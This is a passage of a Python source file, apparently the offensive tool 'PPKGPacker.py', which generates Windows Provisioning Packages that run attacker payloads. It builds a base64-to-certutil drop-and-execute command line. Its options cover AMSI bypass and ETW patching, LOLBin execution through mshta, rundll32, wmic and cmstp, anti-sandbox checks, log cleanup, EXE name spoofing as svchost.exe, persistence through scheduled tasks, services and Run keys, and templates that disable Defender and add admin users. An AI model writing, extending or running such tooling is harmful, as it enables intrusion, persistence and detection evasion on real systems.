    chunk_size = 6000
    if len(b64) <= chunk_size:
        echo_part = f"echo {b64}>{drop}.b64"
    else:
        chunks = [b64[i:i+chunk_size] for i in range(0, len(b64), chunk_size)]
        echo_part = f"echo {chunks[0]}>{drop}.b64"
        for chunk in chunks[1:]:
            echo_part += f" && echo {chunk}>>{drop}.b64"

    evasion_checks = _evasion_cmd(args)
    cleanup_cmds = _cleanup_cmd(args)

    cmdline = (f"{echo_part} && "
               f"certutil -decode {drop}.b64 {drop} >nul 2>&1 && "
               f"{drop}")

    if evasion_checks:
        cmdline = " && ".join(evasion_checks) + " && " + cmdline
    if cleanup_cmds:
        cmdline += " & " + " & ".join(cleanup_cmds)
    cmdline = "cmd /c " + cmdline

    readme = (
        f"# Template: {args.use}\n\n"
        f"{template['description']}\n\n"
        f"Steps: {len(steps)}\n"
        + "\n".join(f"- {s['type']}: {s.get('command', s.get('username', ''))}"
                    for s in steps)
        + f"\n\n## Build\n\n1. `setup.cmd` (first time)\n2. `build.cmd`\n"
    )

    rc = _finalize(args, cmdline, readme,
                   "Corporate System Configuration")
    if rc == 0 and not getattr(args, "dry_run", False):
        print(f"[+] Template '{args.use}':  {args.output_dir}  ({len(steps)} steps)")
    return rc


# ═══════════════════════════════════════════════════════════════════════════
#  CLI PARSER
# ═══════════════════════════════════════════════════════════════════════════

ALL_RUNTIMES = ("bare", "mshta", "rundll32", "wmic", "forfiles", "pcalua", "cmstp")
SCRIPT_RUNTIMES = ("mshta", "rundll32")
CMD_RUNTIMES = ("bare", "wmic", "forfiles", "pcalua", "cmstp", "powershell")


def _add_common_args(parser):
    """Add shared evasion/obfuscation/build options to a subparser."""
    g = parser.add_argument_group("evasion & obfuscation")
    g.add_argument("--obfuscate", action="store_true",
                   help="Obfuscate COM class names + randomize variable names")
    g.add_argument("--delay", type=int, metavar="SEC",
                   help="Sleep N seconds before payload (anti-sandbox)")
    g.add_argument("--check-domain", action="store_true",
                   help="Only fire if target is domain-joined")
    g.add_argument("--check-hostname", metavar="PAT",
                   help="Only fire if hostname contains PATTERN")
    g.add_argument("--check-uptime", type=int, metavar="MIN",
                   help="Only fire if system uptime > N minutes")
    g.add_argument("--cleanup", action="store_true",
                   help="Auto-delete dropped files + clear provisioning logs")
    b = parser.add_argument_group("build options")
    b.add_argument("--dry-run", action="store_true",
                   help="Print CommandLine without writing project files")
    b.add_argument("--random-meta", action="store_true",
                   help="Randomize package name and version")
    b.add_argument("--sign", action="store_true",
                   help="Include signing support in build.ps1 + generate gencert.ps1")
    b.add_argument("--pfx", type=Path, default=None, metavar="FILE",
                   help="PFX certificate file to copy into project")
    b.add_argument("--pfx-password", default=None, metavar="PWD",
                   help="PFX password (hardcoded in build.ps1; omit to prompt)")
    b.add_argument("--seed", type=int, default=None, metavar="N",
                   help="Fixed random seed for reproducible builds")


MAIN_EPILOG = r"""
subcommands:
  user      Create a local user + group membership
  msi       Silent-install an MSI (embedded or URL-fetched)
  exe       Drop + execute an EXE (embedded or URL-fetched)
  run       Write a Run / RunOnce registry value
  cmd       Run an arbitrary command as SYSTEM
  schtask   Create a scheduled task for persistence
  service   Create a Windows service
  multi     Chain multiple payloads from a JSON config
  template  Use a predefined attack profile

runtimes (process-tree parent):
  bare        Direct execution
  powershell  PowerShell (supports --no-amsi, --no-etw)
  mshta       VBScript via mshta.exe (PS-free, windowless)
  rundll32    JScript via mshtml.dll (PS-free, windowless)
  wmic        WMI process create (parent = WmiPrvSE.exe)
  forfiles    forfiles.exe proxy execution
  pcalua      Program Compatibility Assistant
  cmstp       INF-based execution via cmstp.exe

evasion flags (all subcommands):
  --obfuscate     Chr()/fromCharCode() COM names + random var names
  --delay N       Sleep N seconds (anti-sandbox)
  --check-domain  Domain-joined check
  --check-hostname PAT  Hostname filter
  --check-uptime N      Uptime > N minutes
  --cleanup       Auto-cleanup dropped files + event logs

quick examples:
  PPKGPacker.py user --username svc_help --password 'P@ss!' --runtime mshta --obfuscate -o p/user
  PPKGPacker.py msi  --msi ./agent.msi --runtime rundll32 --delay 30 -o p/msi
  PPKGPacker.py exe  --exe ./beacon.exe --spoof-name svchost.exe --obfuscate -o p/exe
  PPKGPacker.py cmd  --command 'calc.exe' --runtime wmic --check-domain -o p/cmd
  PPKGPacker.py schtask --command 'calc.exe' --trigger logon -o p/task
  PPKGPacker.py service --binpath 'C:\agent.exe' -o p/svc
  PPKGPacker.py multi --config chain.json --obfuscate --cleanup -o p/multi
  PPKGPacker.py template --use initial-access --param password='P@ss!' -o p/ia
  PPKGPacker.py template --list
"""


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        prog="PPKGPacker.py",
        description="Generate a Windows Provisioning Package (.ppkg) project.",
        epilog=MAIN_EPILOG,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    sub = p.add_subparsers(
        dest="mode",
        metavar="{user,msi,exe,run,cmd,schtask,service,multi,template}",
        required=True, title="subcommands")

    # --- user -------------------------------------------------------------
    u = sub.add_parser("user", help="Create a local user + group membership.",
                       formatter_class=argparse.RawDescriptionHelpFormatter)
    u.add_argument("--username", required=True, metavar="NAME")
    u.add_argument("--password", required=True, metavar="PWD")
    u.add_argument("--group", default="Administrators", metavar="GROUP")
    u.add_argument("--runtime",
                   choices=("powershell", "mshta", "rundll32",
                            "wmic", "forfiles", "pcalua", "cmstp"),
                   default="powershell", metavar="ENGINE")
    u.add_argument("--no-amsi", action="store_true",
                   help="AMSI bypass (powershell runtime only)")
    u.add_argument("--no-etw", action="store_true",
                   help="ETW patch (powershell runtime only)")
    u.add_argument("--package-name", default=None, metavar="NAME")
    u.add_argument("-o", "--output-dir", required=True, type=Path, metavar="DIR")
    _add_common_args(u)
    u.set_defaults(func=cmd_user)

    # --- msi --------------------------------------------------------------
    m = sub.add_parser("msi", help="Silent-install an MSI.",
                       formatter_class=argparse.RawDescriptionHelpFormatter)
    m.add_argument("--msi", type=Path, default=None, metavar="FILE")
    m.add_argument("--msi-url", default=None, metavar="URL")
    m.add_argument("--silent-args", default="/qn /norestart", metavar="ARGS")
    m.add_argument("--runtime", choices=("mshta", "rundll32", "bare"),
                   default="mshta", metavar="ENGINE")
    m.add_argument("--package-name", default=None, metavar="NAME")
    m.add_argument("-o", "--output-dir", required=True, type=Path, metavar="DIR")
    _add_common_args(m)
    m.set_defaults(func=cmd_msi)

    # --- exe --------------------------------------------------------------
    e = sub.add_parser("exe", help="Drop + execute an EXE.",
                       formatter_class=argparse.RawDescriptionHelpFormatter)
    e.add_argument("--exe", type=Path, default=None, metavar="FILE")
    e.add_argument("--exe-url", default=None, metavar="URL")
    e.add_argument("--exe-args", default=None, metavar="ARGS",
                   help="Arguments to pass to the EXE")
    e.add_argument("--spoof-name", default=None, metavar="NAME",
                   help="Rename dropped file (e.g. svchost.exe)")
    e.add_argument("--runtime", choices=("mshta", "rundll32", "bare"),
                   default="mshta", metavar="ENGINE")
    e.add_argument("--package-name", default=None, metavar="NAME")
    e.add_argument("-o", "--output-dir", required=True, type=Path, metavar="DIR")
    _add_common_args(e)
    e.set_defaults(func=cmd_exe)

    # --- run --------------------------------------------------------------
    r = sub.add_parser("run", help="Write a Run/RunOnce registry value.",
                       formatter_class=argparse.RawDescriptionHelpFormatter)
    r.add_argument("--command", required=True, metavar="CMD")
    r.add_argument("--value-name", default=None, metavar="NAME",
                   help="Registry value name (default: random from pool)")
    r.add_argument("--key", default="runonce",
                   choices=("run", "runonce", "user-run", "user-runonce"))
    r.add_argument("--package-name", default=None, metavar="NAME")
    r.add_argument("-o", "--output-dir", required=True, type=Path, metavar="DIR")
    _add_common_args(r)
    r.set_defaults(func=cmd_run)

    # --- cmd --------------------------------------------------------------
    c = sub.add_parser("cmd", help="Run an arbitrary command as SYSTEM.",
                       formatter_class=argparse.RawDescriptionHelpFormatter)
    c.add_argument("--command", required=True, metavar="CMD")
    c.add_argument("--runtime", choices=ALL_RUNTIMES + ("powershell",),
                   default="bare", metavar="ENGINE")
    c.add_argument("--no-amsi", action="store_true")
    c.add_argument("--no-etw", action="store_true")
    c.add_argument("--package-name", default=None, metavar="NAME")
    c.add_argument("-o", "--output-dir", required=True, type=Path, metavar="DIR")
    _add_common_args(c)
    c.set_defaults(func=cmd_cmd)

    # --- schtask ----------------------------------------------------------
    st = sub.add_parser("schtask", help="Create a scheduled task.",
                        formatter_class=argparse.RawDescriptionHelpFormatter)
    st.add_argument("--command", required=True, metavar="CMD")
    st.add_argument("--task-name", default=None, metavar="NAME",
                    help="Task path+name (default: random credible name)")
    st.add_argument("--trigger", default="logon",
                    choices=("logon", "idle", "minute", "hourly", "daily"))
    st.add_argument("--interval", type=int, default=None, metavar="N",
                    help="Interval for minute/hourly triggers")
    st.add_argument("--run-as", default="SYSTEM", metavar="USER")
    st.add_argument("--runtime", choices=ALL_RUNTIMES,
                    default="bare", metavar="ENGINE")
    st.add_argument("--package-name", default=None, metavar="NAME")
    st.add_argument("-o", "--output-dir", required=True, type=Path, metavar="DIR")
    _add_common_args(st)
    st.set_defaults(func=cmd_schtask)

    # --- service ----------------------------------------------------------
    sv = sub.add_parser("service", help="Create a Windows service.",
                        formatter_class=argparse.RawDescriptionHelpFormatter)
    sv.add_argument("--binpath", required=True, metavar="CMD",
                    help="Service binary path (binpath= argument to sc)")
    sv.add_argument("--service-name", default=None, metavar="NAME",
                    help="Service name (default: random credible name)")
    sv.add_argument("--display-name", default=None, metavar="NAME")
    sv.add_argument("--start-type", default="auto",
                    choices=("auto", "delayed-auto", "demand"))
    sv.add_argument("--runtime", choices=ALL_RUNTIMES,
                    default="bare", metavar="ENGINE")
    sv.add_argument("--package-name", default=None, metavar="NAME")
    sv.add_argument("-o", "--output-dir", required=True, type=Path, metavar="DIR")
    _add_common_args(sv)
    sv.set_defaults(func=cmd_service)

    # --- multi ------------------------------------------------------------
    mu = sub.add_parser("multi", help="Chain multiple payloads from JSON config.",
                        formatter_class=argparse.RawDescriptionHelpFormatter,
                        epilog="""
config format (chain.json):
  {
    "steps": [
      {"type": "cmd", "command": "...", "runtime": "mshta"},
      {"type": "user", "username": "svc", "password": "P@ss!", "runtime": "mshta"},
      {"type": "exe", "exe": "./beacon.exe", "runtime": "mshta"}
    ]
  }

step types: cmd, user, msi, exe, run, schtask, service
""")
    mu.add_argument("--config", required=True, type=Path, metavar="JSON",
                    help="JSON config file with steps array")
    mu.add_argument("--package-name", default=None, metavar="NAME")
    mu.add_argument("-o", "--output-dir", required=True, type=Path, metavar="DIR")
    _add_common_args(mu)
    mu.set_defaults(func=cmd_multi)

    # --- template ---------------------------------------------------------
    tp = sub.add_parser("template", help="Use a predefined attack profile.",
                        formatter_class=argparse.RawDescriptionHelpFormatter,
                        epilog="""
available templates:
  initial-access       Disable Defender + create admin user
  persistence-layered  Schtask + Run key persistence
  deploy-exe           Disable Defender + drop+exec EXE
  recon                System reconnaissance dump
""")
    tp.add_argument("--list", dest="list_templates", action="store_true",
                    help="List available templates")
    tp.add_argument("--use", default=None, metavar="NAME",
                    help="Template name to use")
    tp.add_argument("--param", action="append", metavar="KEY=VALUE",
                    help="Template parameter (repeatable)")
    tp.add_argument("--package-name", default=None, metavar="NAME")
    tp.add_argument("-o", "--output-dir", type=Path, default=None, metavar="DIR")
    _add_common_args(tp)
    tp.set_defaults(func=cmd_template)

    return p.parse_args()


# ═══════════════════════════════════════════════════════════════════════════
#  MAIN
# ═══════════════════════════════════════════════════════════════════════════

def main() -> int:
    print(BANNER, file=sys.stderr)
    args = parse_args()

    if getattr(args, "seed", None) is not None:
        random.seed(args.seed)

    return args.func(args)


if __name__ == "__main__":
    sys.exit(main())
